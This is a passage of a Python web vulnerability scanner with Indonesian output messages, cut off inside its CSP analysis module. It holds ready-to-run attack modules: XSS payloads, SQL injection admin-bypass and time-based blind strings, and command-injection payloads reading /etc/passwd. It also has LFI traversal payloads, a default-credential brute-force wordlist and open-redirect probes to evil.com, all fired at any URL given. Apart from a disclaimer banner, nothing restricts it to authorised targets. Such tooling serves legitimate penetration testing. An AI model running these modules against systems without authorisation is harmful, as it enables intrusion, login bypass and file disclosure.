#!/usr/bin/env python3
r"""
 __   __   _   _  _     ____   ____    _    _   _
 \ \ / /  | | | || |   / ___| / ___|  / \  | \ | |
  \ V /   | | | || |   \___ \| |     / _ \ |  \| |
   | |    | |_| || |___ ___) | |___ / ___ \| |\  |
   |_|     \___/ |_____|____/ \____/_/   \_|_| \_|

  Web Vulnerability Scanner — by VulScan
  Untuk keperluan edukasi & pengujian legal saja.

Penggunaan:
  python vulscan.py -url <URL> -all
  python vulscan.py -url <URL> -xss -sql -cmdi
  python vulscan.py -url <URL> -brute -lfi -csrf

Modul tersedia:
  -all        Jalankan semua modul
  -xss        XSS Reflected + DOM + Stored
  -sql        SQL Injection (error-based + admin bypass)
  -sqliblind  SQL Injection Blind (time-based)
  -cmdi       Command Injection
  -lfi        Local File Inclusion
  -csrf       CSRF Detection
  -brute      Brute Force Login
  -redirect   Open HTTP Redirect
  -session    Weak Session IDs
  -csp        CSP Header Analysis
  -upload     File Upload Vulnerability
"""

import argparse
import sys
import re
import time
import uuid
import urllib.parse
from typing import Optional

try:
    import requests
    from bs4 import BeautifulSoup
except ImportError:
    print("[!] Missing dependencies. Install:")
    print("    pip install requests beautifulsoup4")
    sys.exit(1)

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ═══════════════════════════════════════════════════════
#  WARNA & TAMPILAN
# ═══════════════════════════════════════════════════════

R  = "\033[91m"   # Red
G  = "\033[92m"   # Green
Y  = "\033[93m"   # Yellow
C  = "\033[96m"   # Cyan
W  = "\033[97m"   # White
B  = "\033[1m"    # Bold
RS = "\033[0m"    # Reset

VULN  = f"{R}{B}[VULN]{RS}"
SAFE  = f"{G}[SAFE]{RS}"
INFO  = f"{C}[INFO]{RS}"
WARN  = f"{Y}[WARN]{RS}"
TRY   = f"{Y}[...]{RS}"

def banner():
    print(fr"""
{C}{B}
 __   __   _   _  _     ____   ____    _    _   _
 \ \ / /  | | | || |   / ___| / ___|  / \\  | \\ | |
  \\ V /   | | | || |   \\___ \\| |     / _ \\ |  \\| |
   | |    | |_| || |___ ___) | |___ / ___ \\| |\\  |
   |_|     \\___/ |_____|____/ \\____/_/   \\_|_| \\_|
{RS}
  {W}{B}Web Vulnerability Scanner v2.0{RS}
  {Y}⚠  Hanya untuk sistem yang Anda miliki / izinkan{RS}
  {'─'*54}""")

def section(title: str):
    pad = 52 - len(title)
    print(f"\n{C}{B}┌{'─'*54}┐")
    print(f"│  {title}{' '*pad}│")
    print(f"└{'─'*54}┘{RS}")

def result_row(status: str, detail: str):
    print(f"  {status} {detail}")

# ═══════════════════════════════════════════════════════
#  HTTP HELPERS
# ═══════════════════════════════════════════════════════

SESSION = requests.Session()
SESSION.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                  "AppleWebKit/537.36 (KHTML, like Gecko) "
                  "Chrome/120.0.0.0 Safari/537.36"
})
TIMEOUT = 10

def get(url: str, **kw) -> Optional[requests.Response]:
    try:
        return SESSION.get(url, timeout=TIMEOUT, verify=False,
                           allow_redirects=kw.get("follow", True))
    except Exception:
        return None

def post(url: str, data: dict, **kw) -> Optional[requests.Response]:
    try:
        return SESSION.post(url, data=data, timeout=TIMEOUT, verify=False,
                            allow_redirects=kw.get("follow", True))
    except Exception:
        return None

def get_timed(url: str) -> tuple[Optional[requests.Response], float]:
    try:
        t = time.time()
        r = SESSION.get(url, timeout=20, verify=False, allow_redirects=True)
        return r, time.time() - t
    except Exception:
        return None, 0.0

def post_timed(url: str, data: dict) -> tuple[Optional[requests.Response], float]:
    try:
        t = time.time()
        r = SESSION.post(url, data=data, timeout=20, verify=False, allow_redirects=True)
        return r, time.time() - t
    except Exception:
        return None, 0.0

def extract_forms(html_text: str, base_url: str) -> list:
    soup = BeautifulSoup(html_text, "html.parser")
    forms = []
    for form in soup.find_all("form"):
        action = form.get("action", "")
        method = form.get("method", "get").lower()
        inputs = []
        for inp in form.find_all(["input", "textarea", "select"]):
            inputs.append({
                "type":  inp.get("type", "text").lower(),
                "name":  inp.get("name", ""),
                "value": inp.get("value", ""),
            })
        inputs = [i for i in inputs if i["name"]]

        p = urllib.parse.urlparse(base_url)
        if action.startswith("http"):
            form_url = action
        elif action.startswith("/"):
            form_url = f"{p.scheme}://{p.netloc}{action}"
        elif action in ("", "#"):
            form_url = base_url
        else:
            form_url = base_url.rstrip("/") + "/" + action

        forms.append({"url": form_url, "method": method, "inputs": inputs})
    return forms

def inject_param(base_url: str, param: str, value: str) -> str:
    p = urllib.parse.urlparse(base_url)
    qs = urllib.parse.parse_qs(p.query, keep_blank_values=True)
    qs[param] = [value]
    return urllib.parse.urlunparse(p._replace(query=urllib.parse.urlencode(qs, doseq=True)))

def fill_form(form: dict, payload: str, *, field_types=("text","search","email","url","textarea","number","")) -> dict:
    data = {}
    for i in form["inputs"]:
        t, n = i["type"], i["name"]
        if t in ("submit", "button", "reset", "image"):
            continue
        if t in field_types:
            data[n] = payload
        elif t == "hidden":
            data[n] = i["value"] or "1"
        else:
            data[n] = i["value"] or "test"
    return data

def send_form(form: dict, data: dict, follow=True) -> Optional[requests.Response]:
    if form["method"] == "post":
        return post(form["url"], data, follow=follow)
    qs = urllib.parse.urlencode(data)
    sep = "&" if "?" in form["url"] else "?"
    return get(form["url"] + sep + qs, follow=follow)

# ═══════════════════════════════════════════════════════
#  SHARED RESULTS STORE
# ═══════════════════════════════════════════════════════

RESULTS: dict[str, list] = {}

def add_vuln(module: str, detail: str):
    RESULTS.setdefault(module, []).append(detail)

# ═══════════════════════════════════════════════════════
#  MODUL 1 — XSS (Reflected + DOM + Stored)
# ═══════════════════════════════════════════════════════

XSS_PROBES = [
    {
        "payload": "<script>alert('XSS')</script>",
        "check": lambda s: any(
            t.string and "alert" in t.string for t in s.find_all("script")
        ),
    },
    {
        "payload": "<img src=x onerror=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("onerror") or "") for t in s.find_all("img")
        ),
    },
    {
        "payload": "<svg onload=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("onload") or "") for t in s.find_all("svg")
        ),
    },
    {
        "payload": "<details open ontoggle=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("ontoggle") or "") for t in s.find_all("details")
        ),
    },
    {
        "payload": "<input autofocus onfocus=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("onfocus") or "") for t in s.find_all("input")
        ),
    },
    {
        "payload": "<iframe src=javascript:alert('XSS')>",
        "check": lambda s: any(
            "javascript:alert" in (t.get("src") or "") for t in s.find_all("iframe")
        ),
    },
    {
        "payload": "<video><source onerror=alert('XSS')></video>",
        "check": lambda s: any(
            "alert" in (t.get("onerror") or "") for t in s.find_all("source")
        ),
    },
    {
        "payload": "<marquee onstart=alert('XSS')>x</marquee>",
        "check": lambda s: any(
            "alert" in (t.get("onstart") or "") for t in s.find_all("marquee")
        ),
    },
]

DOM_XSS_SINKS = [
    r"document\.write\s*\(",
    r"innerHTML\s*=",
    r"outerHTML\s*=",
    r"eval\s*\(",
    r"setTimeout\s*\(",
    r"setInterval\s*\(",
    r"location\.href\s*=",
    r"document\.location\s*=",
]

DOM_XSS_SOURCES = [
    r"location\.hash",
    r"location\.search",
    r"location\.href",
    r"document\.URL",
    r"document\.referrer",
]

def _xss_executable(html_text: str, probe: dict) -> bool:
    if probe["payload"] not in html_text:
        return False
    try:
        return probe["check"](BeautifulSoup(html_text, "html.parser"))
    except Exception:
        return False

def scan_xss(target_url: str):
    section("XSS — Reflected + DOM + Stored")
    found_any = False
    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung ke target")
        return

    # ── Reflected XSS via URL params ────────────────────────────────────────
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if params:
        print(f"  {INFO} Testing {len(params)} URL parameter(s) — Reflected XSS...")
        for param in params:
            for probe in XSS_PROBES:
                r = get(inject_param(target_url, param, probe["payload"]))
                if r and _xss_executable(r.text, probe):
                    detail = f"Reflected XSS | param='{param}' | payload: {probe['payload'][:50]}"
                    add_vuln("XSS", detail)
                    result_row(VULN, detail)
                    found_any = True
                    break

    # ── Reflected XSS via Forms ─────────────────────────────────────────────
    forms = extract_forms(resp.text, target_url)
    text_forms = [f for f in forms if not any(i["type"] == "password" for i in f["inputs"])]
    if text_forms:
        print(f"  {INFO} Testing {len(text_forms)} form(s) — Reflected XSS...")
        for i, form in enumerate(text_forms):
            for probe in XSS_PROBES:
                data = fill_form(form, probe["payload"])
                if not data:
                    continue
                r = send_form(form, data)
                if r and _xss_executable(r.text, probe):
                    detail = f"Reflected XSS | form #{i+1} ({form['url']}) | payload: {probe['payload'][:48]}"
                    add_vuln("XSS", detail)
                    result_row(VULN, detail)
                    found_any = True
                    break

    # ── DOM XSS ─────────────────────────────────────────────────────────────
    print(f"  {INFO} Analisis DOM XSS sources & sinks di JavaScript...")
    scripts = BeautifulSoup(resp.text, "html.parser").find_all("script")
    js_code = " ".join(s.string or "" for s in scripts)
    dom_sources = [s for s in DOM_XSS_SOURCES if re.search(s, js_code)]
    dom_sinks   = [s for s in DOM_XSS_SINKS   if re.search(s, js_code)]
    if dom_sources and dom_sinks:
        detail = f"DOM XSS — source: {dom_sources[0]} → sink: {dom_sinks[0]}"
        add_vuln("XSS", detail)
        result_row(VULN, detail)
        found_any = True
    elif dom_sources or dom_sinks:
        result_row(WARN, f"DOM XSS parsial — {'source' if dom_sources else 'sink'} terdeteksi, perlu verifikasi manual")

    # ── Stored XSS ──────────────────────────────────────────────────────────
    if text_forms:
        print(f"  {INFO} Testing Stored XSS — kirim payload, cek persistensi...")
        marker = f"VULSCAN{uuid.uuid4().hex[:8]}"
        stored_payload = f"<script>alert('{marker}')</script>"
        probe_stored = {
            "payload": stored_payload,
            "check": lambda s, m=marker: any(
                t.string and m in t.string for t in s.find_all("script")
            ),
        }
        for i, form in enumerate(text_forms):
            data = fill_form(form, stored_payload)
            if not data:
                continue
            send_form(form, data)  # Kirim payload
            # Cek halaman setelah submit apakah payload tersimpan
            r2 = get(form["url"])
            if r2 and stored_payload in r2.text:
                if probe_stored["check"](BeautifulSoup(r2.text, "html.parser")):
                    detail = f"Stored XSS | form #{i+1} ({form['url']}) — payload persist di DOM!"
                    add_vuln("XSS", detail)
                    result_row(VULN, detail)
                    found_any = True

    if not found_any:
        result_row(SAFE, "Tidak ditemukan XSS (Reflected/DOM/Stored)")

# ═══════════════════════════════════════════════════════
#  MODUL 2 — SQL INJECTION (Error-based + Admin Bypass)
# ═══════════════════════════════════════════════════════

SQL_BYPASS_PAYLOADS = [
    ("' OR '1'='1'--",         "x"),
    ("' OR '1'='1'#",          "x"),
    ("' OR 1=1--",             "x"),
    ("' OR 1=1#",              "x"),
    ("admin'--",               "x"),
    ("admin' #",               "x"),
    ("' OR 'a'='a'--",         "x"),
    ("' OR 'x'='x",            "x"),
    ("1' OR '1'='1'--",        "x"),
    ("' UNION SELECT 1,1--",   "x"),
    ("' UNION SELECT 1,1,1--", "x"),
    ("admin",                  "' OR '1'='1'--"),
    ("admin",                  "' OR 1=1--"),
    ("admin",                  "' OR 'a'='a"),
    ("\" OR \"1\"=\"1\"--",    "x"),
    ("' OR ''='",              "x"),
    (") OR ('1'='1'--",        "x"),
]

SQL_ERROR_RE = re.compile(
    r"sql syntax|mysql_fetch|mysql_num_rows|ORA-\d+|SQLSTATE|"
    r"Unclosed quotation mark|quoted string not properly terminated|"
    r"PostgreSQL.*ERROR|Warning.*mysql|valid MySQL result|"
    r"mssql_query|SQLite3::query|sqlite_query|pg_query|"
    r"Column count doesn't match|SELECT statements have a different number",
    re.IGNORECASE,
)

SQL_PROBES = ["'", "''", "' OR '1'='1", "1 UNION SELECT NULL--"]

def _is_logged_in(r: requests.Response, login_url: str) -> bool:
    soup    = BeautifulSoup(r.text, "html.parser")
    text_lo = r.text.lower()
    url_lo  = r.url.lower()
    orig_lo = login_url.lower().rstrip("/")

    if soup.find("input", {"type": "password"}):
        return False
    if url_lo.rstrip("/") == orig_lo:
        return False
    if any(k in url_lo for k in ("login", "signin", "sign-in", "auth")):
        return False

    signals = [
        bool(soup.find("a", string=re.compile(r"logout|log out|sign out|keluar", re.I))),
        bool(soup.find(attrs={"href": re.compile(r"logout|signout|sign-out", re.I)})),
        any(k in url_lo for k in ("dashboard", "panel", "admin", "welcome", "home", "profile")),
        bool(re.search(r"welcome|selamat datang|logged in|dashboard", text_lo)),
    ]
    return any(signals)

def scan_sqli(target_url: str):
    section("SQL Injection — Error-based & Admin Bypass")
    found_any = False
    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    # ── Error-based via URL params ─────────────────────────────────────────
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if params:
        print(f"  {INFO} Testing {len(params)} URL param(s) — SQL error-based...")
        for param in params:
            for payload in SQL_PROBES:
                r = get(inject_param(target_url, param, payload))
                if r and SQL_ERROR_RE.search(r.text):
                    detail = f"SQL error-based | param='{param}' | payload: {payload}"
                    add_vuln("SQLi", detail)
                    result_row(VULN, detail)
                    found_any = True
                    break

    # ── Admin Bypass via Login Form ────────────────────────────────────────
    forms = extract_forms(resp.text, target_url)
    login_forms = [f for f in forms if any(i["type"] == "password" for i in f["inputs"])]

    if login_forms:
        print(f"  {INFO} Ditemukan {len(login_forms)} login form — mencoba admin bypass ({len(SQL_BYPASS_PAYLOADS)} payload)...")
        for fi, form in enumerate(login_forms):
            ufs = [i for i in form["inputs"] if i["type"] in ("text","email","") and i["name"]]
            pfs = [i for i in form["inputs"] if i["type"] == "password" and i["name"]]
            if not ufs or not pfs:
                continue
            uf, pf = ufs[0]["name"], pfs[0]["name"]
            for idx, (u, p) in enumerate(SQL_BYPASS_PAYLOADS, 1):
                print(f"  {TRY} [{idx:02d}/{len(SQL_BYPASS_PAYLOADS)}] user={u[:25]!r:<28} pass={p[:15]!r}", end="\r")
                data = {}
                for inp in form["inputs"]:
                    t, n = inp["type"], inp["name"]
                    if t in ("submit","button","reset","image"): continue
                    data[n] = u if n==uf else (p if n==pf else (inp["value"] or ("1" if t=="hidden" else "test")))
                r = send_form(form, data)
                if r and _is_logged_in(r, form["url"]):
                    detail = (f"Admin BYPASS BERHASIL | form #{fi+1}\n"
                              f"           user={u!r} | pass={p!r}\n"
                              f"           Redirect → {r.url}")
                    add_vuln("SQLi", detail)
                    print(f"\n  {VULN} {detail}")
                    found_any = True
                    break
            else:
                print(f"\n  {SAFE} Form #{fi+1} tidak bisa di-bypass")
    else:
        result_row(INFO, "Tidak ada login form ditemukan di halaman ini")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan SQL Injection / bypass")

# ═══════════════════════════════════════════════════════
#  MODUL 3 — SQL INJECTION BLIND (Time-based)
# ═══════════════════════════════════════════════════════

SQLI_BLIND_PAYLOADS = [
    "' AND SLEEP(4)-- -",
    "' AND SLEEP(4)#",
    "1' AND SLEEP(4)-- -",
    "\" AND SLEEP(4)-- -",
    "' AND (SELECT * FROM (SELECT(SLEEP(4)))a)-- -",
    "'; WAITFOR DELAY '0:0:4'--",
    "1; WAITFOR DELAY '0:0:4'--",
    "' OR SLEEP(4)-- -",
    "1 AND SLEEP(4)-- -",
]
BLIND_THRESHOLD = 3.5  # detik

def scan_sqliblind(target_url: str):
    section("SQL Injection Blind — Time-based")
    found_any = False
    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    # ── URL params ─────────────────────────────────────────────────────────
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if params:
        print(f"  {INFO} Testing {len(params)} URL param(s) — Blind SQLi (tunggu maks 4 detik/payload)...")
        for param in params:
            for payload in SQLI_BLIND_PAYLOADS:
                print(f"  {TRY} param='{param}' payload={payload[:35]!r}", end="\r")
                r, elapsed = get_timed(inject_param(target_url, param, payload))
                if elapsed >= BLIND_THRESHOLD:
                    detail = f"Blind SQLi (time-based) | param='{param}' | delay={elapsed:.1f}s | payload: {payload}"
                    add_vuln("SQLiBlind", detail)
                    print(f"\n  {VULN} {detail}")
                    found_any = True
                    break
            else:
                print(f"\r  {SAFE} Param '{param}' — tidak ada delay")

    # ── Forms ──────────────────────────────────────────────────────────────
    forms = extract_forms(resp.text, target_url)
    text_forms = [f for f in forms if not any(i["type"]=="password" for i in f["inputs"])]
    if text_forms:
        print(f"  {INFO} Testing {len(text_forms)} form(s) — Blind SQLi...")
        for i, form in enumerate(text_forms):
            for payload in SQLI_BLIND_PAYLOADS[:4]:
                data = fill_form(form, payload)
                if not data: continue
                if form["method"] == "post":
                    r, elapsed = post_timed(form["url"], data)
                else:
                    qs = urllib.parse.urlencode(data)
                    sep = "&" if "?" in form["url"] else "?"
                    r, elapsed = get_timed(form["url"] + sep + qs)
                if elapsed >= BLIND_THRESHOLD:
                    detail = f"Blind SQLi (time-based) | form #{i+1} | delay={elapsed:.1f}s | payload: {payload}"
                    add_vuln("SQLiBlind", detail)
                    result_row(VULN, detail)
                    found_any = True
                    break

    if not found_any:
        result_row(SAFE, "Tidak ditemukan Blind SQL Injection")

# ═══════════════════════════════════════════════════════
#  MODUL 4 — COMMAND INJECTION
# ═══════════════════════════════════════════════════════

CMDI_PAYLOADS_UNIX = [
    "; id",  "| id",  "&& id",  "` id`",  "$(id)",
    "; whoami", "| whoami", "; cat /etc/passwd",
    "| cat /etc/passwd", "; ls -la", "| ls -la",
    "\n id\n", "%0a id",
]
CMDI_PAYLOADS_WIN = [
    "& whoami", "| whoami", "&& whoami",
    "& ipconfig", "| ipconfig", "& dir",
]
CMDI_DETECT = re.compile(
    r"uid=\d+|root:|www-data|daemon:|bin:|nobody:|"
    r"Windows IP|Volume in drive|Directory of|"
    r"total \d+|drwx|\.bashrc|/home/",
    re.IGNORECASE,
)

def scan_cmdi(target_url: str):
    section("Command Injection")
    found_any = False
    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    all_payloads = CMDI_PAYLOADS_UNIX + CMDI_PAYLOADS_WIN
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)

    if params:
        print(f"  {INFO} Testing {len(params)} URL param(s)...")
        for param in params:
            for payload in all_payloads:
                r = get(inject_param(target_url, param, payload))
                if r and CMDI_DETECT.search(r.text):
                    detail = f"Command Injection | param='{param}' | payload: {payload!r} | output terdeteksi"
                    add_vuln("CMDi", detail)
                    result_row(VULN, detail)
                    found_any = True
                    break

    forms = extract_forms(resp.text, target_url)
    text_forms = [f for f in forms if not any(i["type"]=="password" for i in f["inputs"])]
    if text_forms:
        print(f"  {INFO} Testing {len(text_forms)} form(s)...")
        for i, form in enumerate(text_forms):
            for payload in all_payloads:
                data = fill_form(form, payload)
                if not data: continue
                r = send_form(form, data)
                if r and CMDI_DETECT.search(r.text):
                    detail = f"Command Injection | form #{i+1} ({form['url']}) | payload: {payload!r}"
                    add_vuln("CMDi", detail)
                    result_row(VULN, detail)
                    found_any = True
                    break

    if not found_any:
        result_row(SAFE, "Tidak ditemukan Command Injection")

# ═══════════════════════════════════════════════════════
#  MODUL 5 — LOCAL FILE INCLUSION (LFI)
# ═══════════════════════════════════════════════════════

LFI_PAYLOADS = [
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../etc/passwd",
    "../../../etc/passwd%00",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    "....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://input",
    "../../../../windows/system32/drivers/etc/hosts",
    "C:\\windows\\system32\\drivers\\etc\\hosts",
]
LFI_DETECT = re.compile(
    r"root:x:0:0|nobody:x:|daemon:x:|/bin/bash|/bin/sh|"
    r"\[fonts\]|localhost|127\.0\.0\.1",
    re.IGNORECASE,
)

def scan_lfi(target_url: str):
    section("Local File Inclusion (LFI)")
    found_any = False
    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if not params:
        result_row(INFO, "Tidak ada URL parameter. LFI butuh param seperti ?page=X atau ?file=X")
        return

    print(f"  {INFO} Testing {len(params)} URL param(s) dengan {len(LFI_PAYLOADS)} payload LFI...")
    for param in params:
        for payload in LFI_PAYLOADS:
            r = get(inject_param(target_url, param, payload))
            if r and LFI_DETECT.search(r.text):
                detail = f"LFI | param='{param}' | payload: {payload} | isi file terbaca!"
                add_vuln("LFI", detail)
                result_row(VULN, detail)
                found_any = True
                break
        else:
            result_row(SAFE, f"Param '{param}' — tidak rentan LFI")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan LFI")

# ═══════════════════════════════════════════════════════
#  MODUL 6 — CSRF DETECTION
# ═══════════════════════════════════════════════════════

CSRF_TOKEN_RE = re.compile(
    r"csrf|token|nonce|_wpnonce|authenticity_token|__requestverificationtoken",
    re.IGNORECASE,
)

def scan_csrf(target_url: str):
    section("CSRF — Cross-Site Request Forgery")
    found_any = False
    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    forms = extract_forms(resp.text, target_url)
    if not forms:
        result_row(INFO, "Tidak ada form ditemukan di halaman ini"); return

    print(f"  {INFO} Memeriksa {len(forms)} form untuk CSRF protection...")
    for i, form in enumerate(forms):
        state_changing = form["method"] == "post"
        has_csrf_token = any(
            CSRF_TOKEN_RE.search(inp["name"]) or CSRF_TOKEN_RE.search(inp.get("value",""))
            for inp in form["inputs"]
        )
        samesite_ok = False
        for cookie in SESSION.cookies:
            if hasattr(cookie, "get_nonstandard_attr"):
                ss = cookie.get_nonstandard_attr("SameSite", "")
                if ss.lower() in ("strict", "lax"):
                    samesite_ok = True

        method_label = f"[{form['method'].upper()}]"
        if state_changing and not has_csrf_token and not samesite_ok:
            detail = f"CSRF | Form #{i+1} {method_label} {form['url']} — tidak ada CSRF token!"
            add_vuln("CSRF", detail)
            result_row(VULN, detail)
            found_any = True
        elif has_csrf_token:
            result_row(SAFE, f"Form #{i+1} {method_label} — CSRF token terdeteksi ✓")
        else:
            result_row(INFO, f"Form #{i+1} {method_label} {form['url']} — GET form, rendah risiko CSRF")

    if not found_any:
        result_row(SAFE, "Semua form POST memiliki CSRF protection")

# ═══════════════════════════════════════════════════════
#  MODUL 7 — BRUTE FORCE LOGIN
# ═══════════════════════════════════════════════════════

BRUTE_WORDLIST = [
    ("admin",    "admin"),
    ("admin",    "password"),
    ("admin",    "123456"),
    ("admin",    "admin123"),
    ("admin",    "password123"),
    ("admin",    "12345678"),
    ("admin",    "qwerty"),
    ("admin",    "letmein"),
    ("root",     "root"),
    ("root",     "toor"),
    ("root",     "password"),
    ("test",     "test"),
    ("user",     "user"),
    ("user",     "password"),
    ("guest",    "guest"),
    ("admin",    ""),
    ("",         ""),
    ("administrator", "administrator"),
    ("administrator", "password"),
    ("administrator", "admin"),
]

def scan_brute(target_url: str):
    section("Brute Force — Login Form")
    found_any = False
    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    forms = extract_forms(resp.text, target_url)
    login_forms = [f for f in forms if any(i["type"] == "password" for i in f["inputs"])]

    if not login_forms:
        result_row(INFO, "Tidak ada login form (field password) ditemukan"); return

    print(f"  {INFO} Ditemukan {len(login_forms)} login form — mencoba {len(BRUTE_WORDLIST)} kombinasi...")
    for fi, form in enumerate(login_forms):
        ufs = [i for i in form["inputs"] if i["type"] in ("text","email","") and i["name"]]
        pfs = [i for i in form["inputs"] if i["type"] == "password" and i["name"]]
        if not ufs or not pfs:
            continue
        uf, pf = ufs[0]["name"], pfs[0]["name"]

        for idx, (user, passwd) in enumerate(BRUTE_WORDLIST, 1):
            print(f"  {TRY} [{idx:02d}/{len(BRUTE_WORDLIST)}] {user!r:<20} / {passwd!r}", end="\r")
            data = {}
            for inp in form["inputs"]:
                t, n = inp["type"], inp["name"]
                if t in ("submit","button","reset","image"): continue
                data[n] = user if n==uf else (passwd if n==pf else (inp["value"] or ("1" if t=="hidden" else "test")))
            r = send_form(form, data)
            if r and _is_logged_in(r, form["url"]):
                detail = f"Brute Force BERHASIL | user={user!r} | pass={passwd!r} | redirect → {r.url}"
                add_vuln("BruteForce", detail)
                print(f"\n  {VULN} {detail}")
                found_any = True
                break
        else:
            print(f"\n  {SAFE} Form #{fi+1} — {len(BRUTE_WORDLIST)} kombinasi gagal semua")

    if not found_any:
        result_row(SAFE, "Tidak ada kredensial yang berhasil")

# ═══════════════════════════════════════════════════════
#  MODUL 8 — OPEN HTTP REDIRECT
# ═══════════════════════════════════════════════════════

REDIRECT_PARAMS = [
    "url", "redirect", "redirect_url", "return", "return_url",
    "next", "next_url", "goto", "dest", "destination", "link",
    "target", "rurl", "r", "u", "forward", "ref",
]
REDIRECT_PAYLOADS = [
    "https://evil.com",
    "//evil.com",
    "///evil.com",
    "//evil.com/%2f..",
    "https:evil.com",
    "\thttps://evil.com",
    "https://evil\\.com",
    "%2F%2Fevil.com",
    "javascript:alert(1)",
]

def scan_redirect(target_url: str):
    section("Open HTTP Redirect")
    found_any = False
    base_parsed = urllib.parse.urlparse(target_url)
    base_domain = base_parsed.netloc.lower()

    # Test query params di URL
    params = urllib.parse.parse_qs(base_parsed.query)
    redirect_candidates = [p for p in params if p.lower() in REDIRECT_PARAMS]

    # Juga test common redirect param names meski tidak ada di URL
    for rp in REDIRECT_PARAMS:
        if rp not in redirect_candidates:
            redirect_candidates.append(rp)

    print(f"  {INFO} Testing {len(redirect_candidates)} parameter redirect potensial...")
    for param in redirect_candidates:
        for payload in REDIRECT_PAYLOADS:
            test_url = inject_param(target_url, param, payload)
            r = get(test_url, follow=False)
            if r and r.status_code in (301, 302, 303, 307, 308):
                loc = r.headers.get("Location", "")
                loc_domain = urllib.parse.urlparse(loc).netloc.lower()
                if loc_domain and loc_domain != base_domain and "evil.com" in loc_domain:
                    detail = f"Open Redirect | param='{param}' | redirect ke: {loc}"
                    add_vuln("Redirect", detail)
                    result_row(VULN, detail)
                    found_any = True
                    break
            elif r and r.status_code == 200:
                # Beberapa app redirect tanpa 3xx tapi ubah konten
                if "evil.com" in r.url:
                    detail = f"Open Redirect | param='{param}' | landed at: {r.url}"
                    add_vuln("Redirect", detail)
                    result_row(VULN, detail)
                    found_any = True
                    break

    if not found_any:
        result_row(SAFE, "Tidak ditemukan Open HTTP Redirect")

# ═══════════════════════════════════════════════════════
#  MODUL 9 — WEAK SESSION IDs
# ═══════════════════════════════════════════════════════

def scan_session(target_url: str):
    section("Weak Session IDs")
    found_any = False
    sessions_collected = []

    print(f"  {INFO} Mengambil 5 session ID dengan request berulang...")
    for _ in range(5):
        s = requests.Session()
        s.headers.update(SESSION.headers)
        try:
            r = s.get(target_url, timeout=TIMEOUT, verify=False)
            for cookie in r.cookies:
                if any(k in cookie.name.lower() for k in ("sess","session","sid","phpsessid","jsessionid","asp.net_sessionid")):
                    sessions_collected.append({
                        "name": cookie.name,
                        "value": cookie.value,
                        "secure": cookie.secure,
                        "httponly": bool(cookie.has_nonstandard_attr("HttpOnly")),
                        "samesite": cookie.get_nonstandard_attr("SameSite", "None"),
                    })
        except Exception:
            pass

    if not sessions_collected:
        result_row(INFO, "Tidak ada session cookie ditemukan")
        return

    print(f"  {INFO} Ditemukan {len(sessions_collected)} session cookie(s), menganalisis...")
    seen_names: set = set()
    for sc in sessions_collected:
        name = sc["name"]
        val  = sc["value"]
        issues = []

        if len(val) < 16:
            issues.append(f"sangat pendek ({len(val)} karakter)")
        if val.isdigit():
            issues.append("hanya angka (mudah di-brute force)")
        if re.fullmatch(r"[0-9a-f]+", val.lower()) and len(val) < 24:
            issues.append("hex pendek (entropi rendah)")
        if not sc["secure"]:
            issues.append("flag Secure tidak ada (bisa dicuri via HTTP)")
        if not sc["httponly"]:
            issues.append("flag HttpOnly tidak ada (rentan XSS cookie theft)")
        if sc["samesite"].lower() in ("none", ""):
            issues.append("SameSite=None atau tidak di-set (rentan CSRF)")

        if issues and name not in seen_names:
            detail = f"Weak Session | {name}={val[:16]}... | masalah: {', '.join(issues)}"
            add_vuln("WeakSession", detail)
            result_row(VULN, detail)
            found_any = True
            seen_names.add(name)
        elif name not in seen_names:
            result_row(SAFE, f"Cookie '{name}' — atribut keamanan memadai")
            seen_names.add(name)

    # Cek sequential / predictable
    vals = [sc["value"] for sc in sessions_collected if sc["name"] == sessions_collected[0]["name"]]
    if len(vals) >= 3:
        try:
            int_vals = [int(v, 16) if re.fullmatch(r"[0-9a-f]+", v.lower()) else int(v) for v in vals[:3]]
            diffs = [int_vals[i+1] - int_vals[i] for i in range(len(int_vals)-1)]
            if len(set(diffs)) == 1 and diffs[0] != 0:
                detail = f"Session ID SEQUENTIAL! Selisih tetap={diffs[0]} — sangat mudah diprediksi"
                add_vuln("WeakSession", detail)
                result_row(VULN, detail)
                found_any = True
        except Exception:
            pass

    if not found_any:
        result_row(SAFE, "Session ID terlihat cukup aman")

# ═══════════════════════════════════════════════════════
#  MODUL 10 — CSP BYPASS ANALYSIS
# ═══════════════════════════════════════════════════════

def scan_csp(target_url: str):
    section("CSP — Content Security Policy Analysis")
    found_any = False
    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    csp = resp.headers.get("Content-Security-Policy", "")
    if not csp:
        detail = "Tidak ada header CSP sama sekali — semua skrip diizinkan!"
        add_vuln("CSP", detail)
        result_row(VULN, detail)
        return

    result_row(INFO, f"CSP ditemukan: {csp[:80]}{'...' if len(csp)>80 else ''}")
    issues = []

    if "unsafe-inline" in csp:
        issues.append("'unsafe-inline' di-set — inline script/style diizinkan (XSS risk)")
